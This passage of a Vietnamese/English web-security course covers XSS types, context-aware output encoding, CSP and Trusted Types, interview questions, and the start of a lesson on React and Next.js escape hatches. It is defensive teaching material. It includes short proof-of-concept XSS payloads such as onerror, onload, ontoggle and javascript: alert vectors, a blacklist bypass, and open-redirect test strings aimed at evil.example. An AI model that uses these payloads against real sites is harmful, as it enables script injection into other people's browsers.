  <li><strong>Bước 3 — Dùng công cụ tự động:</strong> khi đi làm, kỹ sư bảo mật dùng <strong>Burp Suite</strong> (Proxy + Repeater) để soi nguyên văn phản hồi HTML trước khi trình duyệt chỉnh sửa, dùng <strong>OWASP ZAP</strong> quét động (DAST — Dynamic Application Security Testing), và cài <strong>Semgrep / CodeQL / ESLint</strong> trong CI để quét tĩnh (SAST — Static Application Security Testing) tự động bắt các điểm sink nguy hiểm (bạn sẽ tự chạy các công cụ này ở <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Bài 10.2</a>).</li>
</ul>

<h4>Những sự cố XSS có thật trong lịch sử</h4>
<ul>
  <li><strong>Sâu Samy trên MySpace (tháng 10/2005):</strong> một trong những sự cố Stored XSS nổi tiếng nhất lịch sử web. MySpace cho người dùng tuỳ biến trang hồ sơ và cố chặn thẻ <code>&lt;script&gt;</code> bằng bộ lọc danh sách đen (blacklist). Tác giả Samy Kamkar lợi dụng cách trình duyệt phân tích thuộc tính CSS và tách chuỗi để lách bộ lọc, cài mã Stored XSS tự nhân bản lên trang cá nhân của mình. Bất kỳ ai ghé xem hồ sơ bị nhiễm đều tự động kết bạn với Samy và tự chép chính đoạn mã độc đó sang hồ sơ của mình — lan ra hơn một triệu tài khoản chỉ trong khoảng 20 giờ, buộc MySpace phải tạm ngừng hoạt động để vá. <strong>Bài học:</strong> bộ lọc danh sách đen luôn thua trước mẹo phân tích của trình duyệt; Stored XSS có sức lan truyền theo cấp số nhân.</li>
  <li><strong>Sâu XSS trên TweetDeck (tháng 6/2014):</strong> một nhà nghiên cứu phát hiện TweetDeck không thoát ký tự đúng cách khi xử lý chuỗi chứa biểu tượng trái tim (emoji) trong tweet, khiến thẻ <code>&lt;script class="xss"&gt;</code> chạy thẳng trong ứng dụng TweetDeck của người xem. Dòng tweet thử nghiệm lập tức tự động retweet hàng chục nghìn lần chỉ trong vài phút, buộc Twitter phải tạm tắt dịch vụ TweetDeck để sửa lỗi hiển thị. <strong>Bài học:</strong> ngay cả đội ngũ kỹ sư lớn cũng dính Stored XSS khi bộ phân tích văn bản tuỳ chỉnh (emoji, tự nhận link, Markdown) đi vòng qua lớp tự thoát mặc định.</li>
</ul>

<div class="note-ct"><strong>Bài học từ một dự án sinh viên thật (14/11/2026 — Lỗ hổng tải tệp nội dung chủ động qua URL ký sẵn R2):</strong> khi kiểm thử một dự án sinh viên đang chạy thực tế trong bài lab Object Storage (tái hiện thành công trên MinIO cục bộ, chưa ghi nhận dấu hiệu bị khai thác trên production), nhóm phát hiện hai luồng cấp URL tải tệp ký sẵn (<code>POST /files/presign</code> và <code>presignAttachment</code>) ký thẳng <code>Content-Type</code> do client khai báo mà đi vòng qua chốt kiểm chung <code>assertSafeUploadType</code>. Điều đó cho phép tải lên các tệp web có khả năng chạy mã (HTML, SVG, JS) với đúng kiểu MIME thực thi vào chung bucket trên miền media. Vì sao lỗi tải tệp này lại là nguy cơ <strong>Stored XSS</strong>? Khi trình duyệt mở một tệp <code>.svg</code> hay <code>.html</code> được máy chủ trả về kèm <code>Content-Type: image/svg+xml</code> hoặc <code>text/html</code>, trình duyệt sẽ thực thi ngay thẻ <code>&lt;script&gt;</code> giấu bên trong tệp đó trên chính origin phục vụ tệp! Cách sửa của dự án là đưa mọi nhánh presign qua hàm <code>safePresignContentType()</code>, hạ các tệp HTML/SVG/JS/XML (kiểm theo cả MIME lẫn đuôi tệp) về <code>application/octet-stream</code> để trình duyệt chỉ tải xuống chứ không chạy (học kỹ hơn ở <a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Bài 6.2</a>).</div>

<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">2.1 Ba loại XSS (bài này)</div><div class="lz-nsub">Hiểu bản chất Stored, Reflected, DOM XSS, hậu quả Session Riding và cách mã hoá đầu ra theo ngữ cảnh.</div></div></div>
  <div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">2.2 XSS trong React và Next.js</div><div class="lz-nsub">Cơ chế tự escape của JSX và những cửa thoát như <code>dangerouslySetInnerHTML</code> hay <code>href</code> (<a href="/courses/web-security/learn?lessonSlug=sec-2-2-react">Bài 2.2</a>).</div></div></div>
  <div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">2.3 Làm sạch HTML và Markdown</div><div class="lz-nsub">Dùng DOMPurify và danh sách trắng khi tính năng thật sự cần văn bản có định dạng (<a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Bài 2.3</a>).</div></div></div>
  <div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">2.4 Content Security Policy (CSP)</div><div class="lz-nsub">Thêm lớp lưới bảo vệ do trình duyệt cưỡng chế bằng nonce và chế độ report-only (<a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Bài 2.4</a>).</div></div></div>
  <div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">Các lớp liên quan trong khoá</div><div class="lz-nsub">Phiên <code>HttpOnly</code> (<a href="/courses/web-security/learn?lessonSlug=sec-4-2-phien">4.2</a>), XSS vs CSRF (<a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">5.1</a>), header <code>nosniff</code> (<a href="/courses/web-security/learn?lessonSlug=sec-5-4-header">5.4</a>), và tải tệp an toàn (<a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">6.2</a>).</div></div></div>
</div>

<h3>Ở công ty làm thế nào</h3>
<ul>
  <li><strong>Dấu đỏ khi review Pull Request:</strong> người duyệt code tìm ngay các từ khoá <code>innerHTML</code>, <code>outerHTML</code>, <code>insertAdjacentHTML</code>, <code>document.write</code>, <code>dangerouslySetInnerHTML</code>, <code>th:utext</code>, <code>v-html</code>, thuộc tính HTML không ngoặc kép, <code>href</code>/<code>src</code> động thiếu kiểm giao thức, và <code>JSON.stringify</code> đặt trần trong thẻ <code>&lt;script&gt;</code>.</li>
  <li><strong>Framework an toàn mặc định + rào chắn trong CI:</strong> đội ngũ dựa vào khả năng tự escape của framework (React/Next.js, Thymeleaf <code>th:text</code>) và gắn luật ESLint / Semgrep báo đỏ CI mỗi khi xuất hiện sink nguy hiểm mà chưa có phê duyệt bảo mật rõ ràng.</li>
  <li><strong>Header bảo mật nhiều lớp:</strong> các API trả JSON luôn đặt <code>Content-Type: application/json; charset=utf-8</code> kèm <code>X-Content-Type-Options: nosniff</code> để trình duyệt không bao giờ đoán nhầm JSON hay tệp tải lên thành HTML (<a href="/courses/web-security/learn?lessonSlug=sec-5-4-header">Bài 5.4</a>), phối hợp với cookie phiên <code>HttpOnly</code> (<a href="/courses/web-security/learn?lessonSlug=sec-4-2-phien">Bài 4.2</a>) và chính sách CSP chặt (<a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Bài 2.4</a>).</li>
  <li><strong>Khoá DOM sink ngay ở cấp trình duyệt (Trusted Types):</strong> các đội frontend lớn còn bật chỉ thị CSP <code>require-trusted-types-for 'script'</code> (<strong>Trusted Types</strong>), buộc chính trình duyệt chặn mọi chuỗi thô gán vào các sink nguy hiểm như <code>innerHTML</code> trừ khi đã đi qua một chính sách (policy) được duyệt sẵn. Ta sẽ học chi tiết cách cấu hình CSP và Trusted Types ở <a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Bài 2.4</a>.</li>
</ul>

<h4>Cách làm đúng vs. cách làm CHƯA ĐỦ mà nhiều người tưởng đủ</h4>
<table>
  <thead>
    <tr>
      <th>Cách làm</th>
      <th>Đánh giá</th>
      <th>Vì sao đúng — hoặc vì sao chưa đủ</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><strong>Tự động escape theo ngữ cảnh + <code>textContent</code> + danh sách trắng giao thức URL</strong></td>
      <td><strong>Vá tận gốc</strong></td>
      <td>Khớp đúng bộ phân tích tại điểm xuất (thân HTML, thuộc tính có ngoặc, giao thức URL, JSON nhúng, nút văn bản DOM) nên dữ liệu luôn giữ nguyên là dữ liệu.</td>
    </tr>
    <tr>
      <td><strong>Thư viện làm sạch HTML theo cây AST (DOMPurify / <code>sanitize-html</code>)</strong></td>
      <td><strong>Vá tận gốc (cho rich HTML)</strong></td>
      <td>Phân tích HTML thành cây DOM/AST thật rồi chỉ giữ lại đúng thẻ và thuộc tính an toàn trong danh sách trắng (chi tiết ở <a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Bài 2.3</a>).</td>
    </tr>
    <tr>
      <td><strong>CSP + Trusted Types (<code>require-trusted-types-for 'script'</code>)</strong></td>
      <td><strong>Rào chắn cấp trình duyệt</strong></td>
      <td>Buộc trình duyệt chặn chuỗi thô tại các DOM sink như <code>innerHTML</code> trừ khi tạo bởi policy đã duyệt, đồng thời hạn chế chạy script lạ nếu có lỗi lọt qua (<a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Bài 2.4</a>).</td>
    </tr>
    <tr>
      <td><strong>Dùng regex xoá <code>&lt;script&gt;</code> hay <code>onerror</code> (danh sách đen)</strong></td>
      <td><strong>Chưa đủ</strong></td>
      <td>Rất dễ bị vượt qua bằng <code>&lt;img src=x onerror=...&gt;</code>, <code>&lt;svg/onload=...&gt;</code>, lồng thẻ (<code>&lt;scr&lt;script&gt;ipt&gt;</code>), trộn hoa/thường hoặc HTML entity trong thuộc tính.</td>
    </tr>
    <tr>
      <td><strong>Chỉ bật cờ <code>HttpOnly</code> cho cookie phiên</strong></td>
      <td><strong>Chỉ là lớp phụ</strong></td>
      <td>Chặn được việc đọc <code>document.cookie</code>, nhưng không chặn được Session Riding (gọi API thay nạn nhân), đọc CSRF token trên DOM hay chèn form lừa đảo mật khẩu.</td>
    </tr>
    <tr>
      <td><strong>Dùng một hàm <code>escapeHtml()</code> cho mọi chỗ mà bỏ qua ngữ cảnh</strong></td>
      <td><strong>Chưa đủ</strong></td>
      <td>Bó tay trước <code>href="javascript:alert(1)"</code> (không có ngoặc nhọn HTML), thuộc tính không ngoặc (bị phá bằng dấu cách) và <code>&lt;/script&gt;</code> trong JSON nhúng.</td>
    </tr>
    <tr>
      <td><strong>HTML-encode dữ liệu ngay lúc lưu vào CSDL</strong></td>
      <td><strong>Phản mẫu (nên tránh)</strong></td>
      <td>Làm hỏng dữ liệu khi xuất sang app di động, email hay tệp CSV (<code>O&amp;#39;Brien</code>), và vẫn không cứu được ngữ cảnh URL hay JS. Luôn mã hoá ở <em>điểm xuất ra</em>.</td>
    </tr>
  </tbody>
</table>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<ol>
  <li><strong>"Phân biệt Stored XSS, Reflected XSS và DOM-based XSS. Vì sao DOM XSS có thể lọt qua hoàn toàn log máy chủ và WAF?"</strong><br>
  <em>Cách trả lời ngắn:</em> Stored XSS lưu payload trên máy chủ (CSDL/tệp) và tấn công mọi người mở trang; Reflected XSS phản xạ payload từ một request ngay vào HTML trả về; DOM-based XSS xảy ra hoàn toàn trong JavaScript phía trình duyệt khi lấy dữ liệu từ Source (như <code>location.hash</code>) đổ vào Sink nguy hiểm (như <code>innerHTML</code>). Vì trình duyệt không bao giờ gửi phần <code>#fragment</code> sau dấu <code>#</code> lên máy chủ trong request HTTP, cả log máy chủ lẫn tường lửa WAF đều không thấy payload.</li>
  <li><strong>"Cookie phiên đăng nhập đã bật <code>HttpOnly</code> rồi thì lỗ hổng XSS còn nghiêm trọng không?"</strong><br>
  <em>Cách trả lời ngắn:</em> vẫn cực kỳ nghiêm trọng. <code>HttpOnly</code> chỉ ngăn JavaScript đọc chuỗi cookie qua <code>document.cookie</code> (giúp giảm nguy cơ tuồn nguyên cookie ra ngoài), nhưng mã độc XSS chạy cùng origin vẫn thực hiện được <strong>Session Riding</strong> — gọi thẳng API bằng <code>fetch()</code> trong khi trình duyệt tự đính kèm cookie <code>HttpOnly</code>, đọc luôn CSRF token đang nằm trên DOM, dựng form giả trộm mật khẩu hoặc thực hiện thao tác quản trị thay nạn nhân.</li>
  <li><strong>"XSS khác CSRF ở điểm nào và hai lỗ hổng này liên quan với nhau thế nào?"</strong><br>
  <em>Cách trả lời ngắn:</em> XSS lợi dụng việc <strong>trình duyệt người dùng tin vào trang web</strong> (chạy JS tuỳ ý ngay trong origin của trang bị lỗi, đọc và sửa được toàn bộ DOM lẫn kết quả API). CSRF lợi dụng việc <strong>máy chủ tin vào trình duyệt người dùng</strong> (lừa trình duyệt tự gửi một request mù sang trang nạn nhân kèm cookie, nhưng kẻ xấu không đọc được nội dung trả về — xem <a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Bài 5.1</a>). Nếu trang web có XSS, kẻ xấu đọc được luôn CSRF token trên trang nên phá vỡ hoàn toàn lớp phòng thủ CSRF.</li>
  <li><strong>"Blind Stored XSS và Mutation XSS (mXSS) là gì?"</strong><br>
  <em>Cách trả lời ngắn:</em> <strong>Blind Stored XSS</strong> là Stored XSS mà payload không nổ trên giao diện kẻ xấu thấy được, mà nổ ở màn hình nội bộ khác (như bảng duyệt bài của admin hay cổng CSKH). <strong>Mutation XSS (mXSS)</strong> xảy ra khi một chuỗi HTML trông vô hại lúc bộ lọc kiểm tra, nhưng khi gán vào <code>innerHTML</code> thì bộ phân tích HTML dễ tính của trình duyệt tự "sửa lỗi" và biến đổi nó thành thẻ/sự kiện thực thi được — đó là lý do khi cần lọc rich HTML phải dùng thư viện chuẩn hiểu trình duyệt như DOMPurify (<a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Bài 2.3</a>).</li>
</ol>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
<ol>
  <li>Tạo thư mục <code>xss-lab</code> trên máy bạn, chép <code>01-ba-loai-xss-lo-hong.mjs</code> và <code>02-hau-qua-that-session-riding.mjs</code> rồi chạy cả hai bằng lệnh <code>node</code>. Trong <code>01-ba-loai-xss-lo-hong.mjs</code>, thêm một ca thử thứ tư cho Reflected XSS với chuỗi <code>&lt;details open ontoggle="pwn()"&gt;</code> và kiểm chứng hàm <code>detectExecutableMarkup</code> phát hiện được sự kiện <code>ontoggle</code>.</li>
  <li>Chép <code>03-va-theo-ngu-canh.mjs</code> và <code>04-test-hoi-quy-xss.mjs</code> vào <code>xss-lab</code> rồi chạy <code>node --test 04-test-hoi-quy-xss.mjs</code> để thấy cả 5 bài test gốc đều xanh.</li>
  <li>Trong <code>04-test-hoi-quy-xss.mjs</code>, viết thêm bài test thứ 6 kiểm tra: <code>safeHref('vbscript:msgbox(1)')</code> trả về <code>'#'</code>, <code>safeHref('//evil.example/phish')</code> trả về <code>'#'</code>, <code>safeHref('/&#92;&#92;evil.example')</code> trả về <code>'#'</code>, và <code>renderProfileLinkSafe('Click "me"', 'https://labflow.local/rooms/B301')</code> thoát đúng hai dấu ngoặc kép trong nhãn liên kết thành <code>&amp;quot;</code>.</li>
  <li>Chạy lại <code>node --test 04-test-hoi-quy-xss.mjs</code> để xác nhận toàn bộ bài test chạy xanh không lỗi nào.</li>
</ol>
<p><strong>Đạt khi:</strong> lệnh <code>node --test 04-test-hoi-quy-xss.mjs</code> in ra <code>tests 6</code>, <code>pass 6</code>, <code>fail 0</code>, và bạn giải thích được trong một câu vì sao <code>safeHref</code> chặn cả <code>//evil.example/phish</code> lẫn <code>/&#92;evil.example</code> nhưng vẫn cho phép <code>/rooms/B301</code>.</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">Cross-Site Scripting (XSS — chèn kịch bản liên trang, CWE-79)</span><span class="v">Lỗ hổng tiêm mã xảy ra khi dữ liệu không tin cậy bị trình duyệt hiểu thành HTML hoặc JavaScript thực thi ngay trong origin của trang web.</span></div>
  <div class="kv"><span class="k">Same-Origin Policy (SOP — chính sách cùng nguồn gốc)</span><span class="v">Luật cô lập cốt lõi của trình duyệt ngăn mã nguồn từ origin này (giao thức + tên miền + cổng) đọc DOM hay phản hồi đã xác thực của origin khác.</span></div>
  <div class="kv"><span class="k">Stored XSS (XSS lưu trữ / bền vững)</span><span class="v">XSS mà mã độc được cất trong kho lưu trữ phía máy chủ (CSDL, tệp, log) và tự chạy trên trình duyệt của mọi người ghé xem nội dung đó.</span></div>
  <div class="kv"><span class="k">Reflected XSS (XSS phản xạ)</span><span class="v">XSS mà mã độc gửi kèm trong một request (tham số URL hoặc form) rồi bị máy chủ in thẳng lại vào trang HTML trả về ngay lúc đó.</span></div>
  <div class="kv"><span class="k">DOM-based XSS (XSS dựa trên DOM — Source &amp; Sink)</span><span class="v">XSS chạy hoàn toàn ở JavaScript phía trình duyệt khi dữ liệu từ một Source không tin cậy (như <code>location.hash</code>) chảy vào một Sink nguy hiểm (như <code>innerHTML</code>).</span></div>
  <div class="kv"><span class="k">Session Riding (mượn phiên đăng nhập)</span><span class="v">Kỹ thuật dùng XSS trong tab của nạn nhân để gửi request cùng origin kèm sẵn cookie phiên — vẫn thành công ngay cả khi cookie đã bật <code>HttpOnly</code>.</span></div>
  <div class="kv"><span class="k">Context-aware output encoding (mã hoá đầu ra theo ngữ cảnh)</span><span class="v">Thoát ký tự hoặc kiểm tra dữ liệu khớp đúng bộ phân tích tại vị trí xuất ra (thân HTML, thuộc tính có ngoặc, giao thức URL, JSON nhúng hay nút văn bản DOM).</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
  <li>XSS xảy ra khi dữ liệu người dùng chưa tin cậy vượt ranh giới sang HTML/JavaScript ngay trong trình duyệt nạn nhân, phá vỡ Chính sách cùng nguồn gốc (SOP) từ bên trong.</li>
  <li>Ghi nhớ rạch ròi ba loại: <strong>Stored</strong> nằm trong kho lưu trữ và đánh vào mọi người xem (gồm cả admin qua Blind Stored XSS); <strong>Reflected</strong> nằm trong đường link/request; <strong>DOM-based</strong> chạy thuần trong JS trình duyệt và có thể ẩn hoàn toàn khỏi log máy chủ lẫn WAF qua <code>location.hash</code>.</li>
  <li>Truy vấn SQL tham số hoá chặn được SQLi nhưng <strong>không</strong> chặn Stored XSS; cookie <code>HttpOnly</code> giảm nguy cơ lộ chuỗi cookie nhưng <strong>không</strong> chặn được Session Riding hay trộm CSRF token từ DOM.</li>
  <li>Vá theo đúng ngữ cảnh đầu ra: HTML-escape cho thân thẻ và thuộc tính <em>có ngoặc kép</em>, lọc danh sách trắng <code>http:</code>/<code>https:</code> (hoặc đường dẫn tương đối một dấu <code>/</code>, chặn <code>//</code> và <code>/&#92;</code>) cho URL, thoát <code>&lt;</code> thành <code>&#92;u003c</code> cho JSON trong <code>&lt;script&gt;</code>, và dùng <code>textContent</code> thay cho <code>innerHTML</code>.</li>
  <li>Không bao giờ dùng regex danh sách đen để xoá <code>&lt;script&gt;</code> hay HTML-encode trước khi lưu CSDL — luôn mã hoá ngay tại điểm xuất (hoặc dùng DOMPurify nếu bắt buộc cho phép rich HTML).</li>
  <li>Khoá bản vá bằng test hồi quy tự động và xếp thêm các lớp bảo vệ gồm framework tự escape (React/Thymeleaf), header <code>nosniff</code>, cờ <code>HttpOnly</code>, Content Security Policy (CSP) và Trusted Types.</li>
</ul>

<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Cross-Site Scripting Prevention Cheat Sheet</span><span class="lc-sub">Tài liệu tham khảo chuẩn mực nhất cho lập trình viên về quy tắc mã hoá theo từng ngữ cảnh HTML, thuộc tính, URL, CSS và JavaScript.</span></span>
</a>
<a class="link-card" href="https://portswigger.net/web-security/cross-site-scripting" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">PortSwigger Web Security Academy: Cross-Site Scripting (XSS)</span><span class="lc-sub">Bộ bài thực hành tương tác miễn phí phủ đủ Reflected, Stored, DOM-based XSS, thoát ngữ cảnh và hậu quả thực tế trong môi trường an toàn.</span></span>
</a>
<a class="link-card" href="https://cwe.mitre.org/data/definitions/79.html" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">MITRE CWE-79: Improper Neutralization of Input During Web Page Generation</span><span class="lc-sub">Đặc tả chính thức về nhóm lỗ hổng Cross-Site Scripting được ánh xạ vào mục Injection trong OWASP Top 10.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-2-2-react">
  <span class="lc-ico">➡️</span>
  <span class="lc-body"><span class="lc-title">Bài tiếp theo: 2.2 — XSS trong React và Next.js</span><span class="lc-sub">Xem React tự thoát ký tự ở đâu và những cái bẫy thật (dangerouslySetInnerHTML, href javascript:, trạng thái SSR) vẫn làm hở XSS.</span></span>
</a>
<a class="link-card" href="/courses/web-foundations">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">Khoá liên quan: Nền tảng Lập trình Web</span><span class="lc-sub">Ôn lại cách trình duyệt phân tích HTML, cây DOM, cấu trúc URL và vòng đời dựng trang từ con số 0.</span></span>
</a>
</div>
`,
    },
    {
      title: "2.2 — XSS in React and Next.js|||2.2 — XSS trong React và Next.js",
      slug: "sec-2-2-react",
      type: "LESSON",
      isFreePreview: true,
      description: "Hiểu cơ chế tự escape và dấu ấn $$typeof trong React/Next.js, thấy tận mắt năm cửa thoát hiểm gây XSS (dangerouslySetInnerHTML, href javascript:, DOM ref, trải prop, JSON-LD SSR) rồi tự tay vá, quét tĩnh và viết test hồi quy.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 2 · Lesson 2.2 · Cross-site scripting (XSS)</span>
<h2>React auto-escapes JSX text — until you open one of its escape hatches</h2>
<p class="lead">One of the most common sentences you will hear in student projects and junior interviews is: <em>"We use React and Next.js, so we don't have to worry about XSS."</em> That statement is dangerously half-true. React's JSX rendering layer does automatically escape normal text nodes, which eliminates a huge class of accidental HTML-concatenation bugs from <a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Lesson 2.1</a> (<strong>CWE-79</strong>, under <strong>A05:2025 Injection</strong>, formerly <strong>A03:2021 Injection</strong>). Yet React and Next.js still ship five deliberate escape hatches — <code>dangerouslySetInnerHTML</code>, unvalidated <code>href</code> URLs, direct DOM refs (<code>ref.current.innerHTML</code>), untrusted prop spreading, and server-side JSON-LD <code>&lt;script&gt;</code> tags — and opening any one of them brings full XSS right back. In this lesson you will see how React's protection actually works under the hood, break all five escape hatches locally, fix each one cleanly, scan a sample codebase automatically, and lock the fixes down with regression tests.</p>

<div class="callout warn"><strong>Ethical boundary first:</strong> every XSS payload and server-rendering demo in this lesson runs strictly inside your own local Node.js scripts on your own machine (never touching external hosts). Never test XSS payloads against a school portal, a friend's deployed site, or any web application you do not own and have written permission to test.</div>

<h3>How React's auto-escaping actually works — and why it stops at the glass</h3>
<p>Picture a bank teller sitting behind a tall sheet of <strong>bulletproof glass</strong>. Customers slide handwritten deposit slips through the narrow tray at the bottom. Even if a customer writes <em>"URGENT BANK ORDER: TRANSFER ALL CASH TO ME"</em> on the slip, the teller never treats that slip as an internal memo from the bank director — it stays plain customer <strong>data</strong>. React's JSX expression syntax <code>&lt;p&gt;{userBio}&lt;/p&gt;</code> works just like that bulletproof glass: any string inside curly braces is treated strictly as text, never as HTML markup.</p>
<p>However, the bank counter also has <strong>five emergency side hatches</strong> — a raw document chute for pre-formatted brochures (<code>dangerouslySetInnerHTML</code>), a direct wire for external links (<code>href</code>), a back-room hook reaching straight past the counter (<code>ref.current.innerHTML</code>), an open tray for bulk cards (<code>{...props}</code>), and a sealed script box for search-engine metadata (JSON-LD <code>&lt;script&gt;</code>). If a developer unlocks any of those five hatches and feeds untrusted user input straight through it, the bulletproof glass in the middle cannot stop the attack.</p>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-2-2-react-a1.webp" alt="Diagram showing a protective glass barrier converting red sparks into harmless gray cubes in the center, while five open side hatches let red sparks bypass the shield into a browser window."></p>
<p><em>Above:</em> normal JSX text passes through React's auto-escape shield and turns into harmless plain text. Five common escape hatches — <code>dangerouslySetInnerHTML</code>, unvalidated <code>href</code>/<code>router.push</code> URLs, direct DOM refs (<code>ref.current.innerHTML</code>), untrusted prop spreading <code>{...props}</code>, and raw <code>JSON.stringify</code> inside a Next.js <code>&lt;script&gt;</code> tag — route attacker payloads straight around the shield into the browser.</p>

<p>To understand <em>why</em> JSX protects text automatically (and where that protection ends), trace what happens from the moment you write a JSX component until pixels appear in the browser:</p>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">1. JSX compile</span><span class="lz-v">A build tool (SWC/Babel in Next.js) turns <code>&lt;div className="bio"&gt;{bio}&lt;/div&gt;</code> into a function call creating a plain JavaScript descriptor: <code>{ $$typeof: Symbol.for('react.element'), type: 'div', props: { className: 'bio', children: bio } }</code> (React 19 uses <code>Symbol.for('react.transitional.element')</code>).</span></div>
  <div class="lz-layer"><span class="lz-k">2. $$typeof check</span><span class="lz-v">Before rendering an object as a component node, React checks <code>$$typeof</code>. Because <code>JSON.parse()</code> can never produce a JavaScript <code>Symbol</code>, an attacker who injects a fake element object via an API JSON response is blocked immediately.</span></div>
  <div class="lz-layer"><span class="lz-k">3. CSR vs. SSR</span><span class="lz-v"><strong>In the browser (CSR):</strong> React creates a DOM <code>Text</code> node (<code>document.createTextNode(bio)</code> / <code>textContent</code>) — never <code>innerHTML</code>. <strong>On the Next.js server (SSR):</strong> React's server renderer encodes <code>&amp;</code>, <code>&lt;</code>, <code>&gt;</code>, <code>"</code>, <code>'</code> into HTML entities before streaming HTML to the browser.</span></div>
  <div class="lz-layer"><span class="lz-k">4. Browser paint</span><span class="lz-v">If <code>bio</code> is <code>&lt;img src=x onerror=alert(1)&gt;</code>, the user literally sees those punctuation characters printed on screen. No <code>&lt;img&gt;</code> element is ever created and no JavaScript runs.</span></div>
</div>

<p><strong>Quick JavaScript syntax note — what is <code>Symbol.for(...)</code>?</strong> In JavaScript, a <code>Symbol</code> is a unique primitive token that cannot be forged by plain JSON text. Calling <code>Symbol.for('react.element')</code> looks up (or creates) one shared symbol in JavaScript's global symbol registry:</p>

<pre><code class="language-javascript"><span class="tok-comment">// Illustrative JS syntax example (3 lines) — why JSON cannot forge a Symbol</span>
const tag = Symbol.for('react.element');
const fromJson = JSON.parse('{"$$typeof":"react.element","type":"div"}');
console.log(fromJson.$$typeof === tag); <span class="tok-comment">// false — a string never equals a Symbol</span></code></pre>

<p>React introduced <code>$$typeof</code> back in <strong>React 0.14</strong> specifically to defeat a real vulnerability class called <strong>JSON-injected fake React elements</strong>: if a server or database mistakenly stored an attacker-controlled JSON object where the frontend expected a string or child node, <code>{ "$$typeof": ..., "type": "div", "props": { "dangerouslySetInnerHTML": { "__html": "..." } } }</code> can never pass the <code>Symbol</code> check. You will verify this exact defence in Demo 1.</p>

<table>
  <thead>
    <tr>
      <th>React / Next.js pattern</th>
      <th>Auto-protected by React?</th>
      <th>Why / What can still go wrong</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><code>&lt;p&gt;{userText}&lt;/p&gt;</code></td>
      <td><strong>Yes</strong> (CSR &amp; SSR)</td>
      <td>Rendered as a DOM <code>Text</code> node on client and HTML-escaped on server.</td>
    </tr>
    <tr>
      <td><code>&lt;input value={userText} /&gt;</code> or <code>title={userText}</code></td>
      <td><strong>Yes</strong> (CSR &amp; SSR)</td>
      <td>React escapes attribute values in SSR and sets DOM properties safely in CSR.</td>
    </tr>
    <tr>
      <td><code>&lt;div dangerouslySetInnerHTML={{ __html: raw }} /&gt;</code></td>
      <td><strong>No</strong></td>
      <td>Explicitly tells React to skip escaping and inject raw HTML markup.</td>
    </tr>
    <tr>
      <td><code>&lt;a href={userUrl}&gt;</code> / <code>&lt;Link href={userUrl}&gt;</code> / <code>router.push(url)</code></td>
      <td><strong>Not enough</strong></td>
      <td>HTML escaping does not alter <code>javascript:</code> or <code>//evil.example</code>. React 16.9–18 only warns in dev; React 19 blocks <code>javascript:</code> (including obfuscated variants) in JSX <code>href</code>/<code>src</code>, but NOT <code>router.push</code>, <code>window.location</code>, <code>window.open</code>, <code>data:</code>, or open redirects (<code>//</code>, <code>/&#92;</code>).</td>
    </tr>
    <tr>
      <td><code>ref.current.innerHTML = userText</code></td>
      <td><strong>No</strong></td>
      <td>Direct browser DOM API call inside <code>useEffect</code> bypasses React completely (DOM XSS).</td>
    </tr>
    <tr>
      <td><code>&lt;div {...apiProps} /&gt;</code></td>
      <td><strong>No</strong></td>
      <td>Attacker-controlled JSON keys can smuggle <code>dangerouslySetInnerHTML</code>, <code>href</code>, or event handlers.</td>
    </tr>
    <tr>
      <td><code>&lt;script type="application/ld+json" dangerouslySetInnerHTML={{ __html: JSON.stringify(obj) }} /&gt;</code></td>
      <td><strong>No</strong></td>
      <td><code>JSON.stringify</code> leaves <code>&lt;/script&gt;</code> unescaped, breaking out of the script tag during SSR.</td>
    </tr>
  </tbody>
</table>

<h3>Escape Hatch 1: <code>dangerouslySetInnerHTML</code> — and why most features do not need it</h3>
<p>React's authors gave <code>dangerouslySetInnerHTML={{ __html: ... }}</code> an intentionally awkward, frightening name for two reasons: first, to force you to pause and think twice before typing it; second, so security engineers and automated linters can find every occurrence in a codebase with a single search. Passing an object <code>{ __html: string }</code> instead of a plain string also prevents accidentally passing a raw text variable by mistake.</p>
<p>In real student projects (like a university SWP391 portal or a Next.js course platform), developers usually reach for <code>dangerouslySetInnerHTML</code> in two situations:</p>
<ul>
